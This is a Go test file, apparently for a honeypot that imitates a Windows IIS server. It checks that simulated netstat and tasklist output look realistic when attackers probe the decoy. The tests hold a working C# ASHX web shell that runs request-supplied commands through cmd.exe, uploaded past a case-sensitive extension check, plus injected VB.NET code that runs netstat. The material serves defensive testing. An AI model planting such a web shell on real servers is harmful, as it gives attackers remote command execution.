package core

import (
	"bytes"
	"context"
	"crypto/tls"
	"fmt"
	"mime/multipart"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"regexp"
	"strings"
	"testing"
)

// A WinRM or SMB shell's connection is the client's to the web host's port; another host, or a
// shell that came through an SSH forward (no peer), has none.
func TestShellConn(t *testing.T) {
	s := load(t)
	w := s.P.world
	addr := w.WinHost(w.Web.Host).Addr
	if c := s.shellConn(strings.ToLower(w.Web.Host), 5985, "192.0.2.5:50123"); c == nil || c.Local != addr+":5985" || c.Remote != "192.0.2.5:50123" {
		t.Errorf("web host: %+v", c)
	}
	for _, tc := range [][2]string{{w.Web.Host, ""}, {w.Web.Host, "192.0.2.5"}, {"BWP-DC01", "192.0.2.5:50123"}} {
		if c := s.shellConn(tc[0], 445, tc[1]); c != nil {
			t.Errorf("%s from %q: %+v", tc[0], tc[1], c)
		}
	}
}

// netstat through NemesIIS and through an uploaded web shell shows the request's own connection
// (the client's address and port, held by http.sys, PID 4) and the app pool's connection to the
// database its web.config names, under the w3wp.exe PID tasklist shows. REMOTE_PORT is the
// client's port.
func TestNetstatEstablished(t *testing.T) {
	q := func(v string) string { return "\u201c" + v + "\u201d" }
	n := newNemTest(t)
	web := n.s.P.world.WinHost(n.s.P.world.Web.Host)
	db := regexp.MustCompile(`(?m)^  TCP    ` + regexp.QuoteMeta(web.Addr) + `:\d+ +[\d.]+:5432 +ESTABLISHED +4872\r$`)
	rec := n.send("GET", "nemnet", nil, false, []string{"Dim p As New Diagnostics.Process()", "p.StartInfo.FileName = " + q("cmd.exe"),
		"p.StartInfo.Arguments = " + q("/c netstat -ano"), "p.StartInfo.UseShellExecute = False",
		"p.StartInfo.RedirectStandardOutput = True", "p.Start()", "Response.Write(p.StandardOutput.ReadToEnd())",
		"Response.Write(Request.ServerVariables(" + q("REMOTE_PORT") + "))"})
	own := fmt.Sprintf("  TCP    %-23s%-23sESTABLISHED     4\r\n", web.Addr+":80", "192.0.2.1:1234")
	if b := rec.Body.String(); rec.Code != 200 || !strings.Contains(b, own) || !db.MatchString(b) || !strings.HasSuffix(b, "\r\n1234") {
		t.Fatalf("NemesIIS: %d\n%s", rec.Code, b)
	}

	s, _ := netServer(t)
	page := ""
	for _, pl := range s.enabled {
		for _, m := range pl.Modules {
			if m.Respond.Kind == "upload" {
				page = m.Match.Path
			}
		}
	}
	var form bytes.Buffer
	mw := multipart.NewWriter(&form)
	fw, _ := mw.CreateFormFile("document", "ns.ASHX") // the upload's extension check is case-sensitive
	fw.Write([]byte("<%@ WebHandler Language=\"C#\" Class=\"H\" %>\nusing System.Diagnostics;\npublic class H : System.Web.IHttpHandler { public void ProcessRequest(System.Web.HttpContext c) {\n" +
		" var p = new ProcessStartInfo(\"cmd.exe\", \"/c \" + c.Request[\"c\"]); p.UseShellExecute = false; p.RedirectStandardOutput = true;\n" +
		" c.Response.Write(Process.Start(p).StandardOutput.ReadToEnd()); }\n public bool IsReusable { get { return false; } } }"))
	mw.Close()
	up := httptest.NewRequest("POST", page, &form)
	up.RemoteAddr = "192.0.2.99:40000"
	up.Header.Set("User-Agent", "netstat-test")
	up.Header.Set("Content-Type", mw.FormDataContentType())
	rec = httptest.NewRecorder()
	s.ServeHTTP(rec, up)
	m := regexp.MustCompile(`href="([^"]+ns\.ASHX)"`).FindStringSubmatch(rec.Body.String())
	if m == nil {
		t.Fatalf("upload to %s: %d, no shell named", page, rec.Code)
	}
	for _, c := range []string{"netstat -ano", "tasklist"} {
		run := httptest.NewRequest("POST", m[1], strings.NewReader(url.Values{"c": {c}}.Encode()))
		run.RemoteAddr = "192.0.2.99:40123"
		run.Header.Set("User-Agent", "netstat-test")
		run.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		rec = httptest.NewRecorder()
		s.ServeHTTP(rec, run)
		b := rec.Body.String()
		switch {
		case c == "tasklist" && !regexp.MustCompile(`w3wp\.exe +4872 `).MatchString(b):
			t.Errorf("tasklist: %d\n%s", rec.Code, b)
		case c != "tasklist" && (!strings.Contains(b, fmt.Sprintf("  TCP    %-23s%-23sESTABLISHED     4\r\n", web.Addr+":80", run.RemoteAddr)) || !db.MatchString(b)):
			t.Errorf("web shell: %d\n%s", rec.Code, b)
		}
	}
}

// SERVER_PORT and the local port of netstat's row for the request are the site's port that took
// it: 80, or 443 over TLS, and La Brea's own listener port (8080 behind a port map) maps to the
// site's. A port the Host header names (the client sets it) is not used.
func TestServerPortNotHost(t *testing.T) {
	q := func(v string) string { return "\u201c" + v + "\u201d" }
	n := newNemTest(t)
	web := n.s.P.world.WinHost(n.s.P.world.Web.Host)
	code := nemPath("Dim p As New Diagnostics.Process()", "p.StartInfo.FileName = "+q("cmd.exe"),
		"p.StartInfo.Arguments = "+q("/c netstat -ano"), "p.StartInfo.UseShellExecute = False",
		"p.StartInfo.RedirectStandardOutput = True", "p.Start()", "Response.Write(p.StandardOutput.ReadToEnd())",
		"Response.Write(Request.ServerVariables("+q("SERVER_PORT")+"))")
	for i, tc := range []struct {
		host  string
		tls   bool
		local int // La Brea's listener port; 0 for none (a forward)
		want  string
	}{
		{"example.com:445", false, 0, "80"},
		{"example.com:3389", true, 0, "443"},
		{"192.0.2.10:3389", false, 8080, "80"},
		{"example.com:445", true, 8443, "443"},
		{"example.com:3389", false, 443, "443"},
	} {
		req := httptest.NewRequest("GET", code, nil)
		req.Host = tc.host
		req.Header.Set("User-Agent", fmt.Sprintf("port-test-%d", i))
		if tc.tls {
			req.TLS = &tls.ConnectionState{}
		}
		if tc.local != 0 {
			req = req.WithContext(context.WithValue(req.Context(), http.LocalAddrContextKey, &net.TCPAddr{IP: net.IPv4(192, 0, 2, 10), Port: tc.local}))
		}
		rec := httptest.NewRecorder()
		n.s.handle(rec, req)
		b := rec.Body.String()
		own := fmt.Sprintf("  TCP    %-23s%-23sESTABLISHED     4\r\n", web.Addr+":"+tc.want, req.RemoteAddr)
		_, hostPort, _ := strings.Cut(tc.host, ":")
		wrong := regexp.MustCompile(`(?m)^  TCP    ` + regexp.QuoteMeta(web.Addr+":"+hostPort) + ` +[\d.:]+ +ESTABLISHED`)
		if rec.Code != 200 || !strings.Contains(b, own) || wrong.MatchString(b) || !strings.HasSuffix(b, "\r\n"+tc.want) {
			t.Errorf("Host %s, TLS %v, listener %d: %d, want SERVER_PORT %s\n%s", tc.host, tc.tls, tc.local, rec.Code, tc.want, b)
		}
	}
}
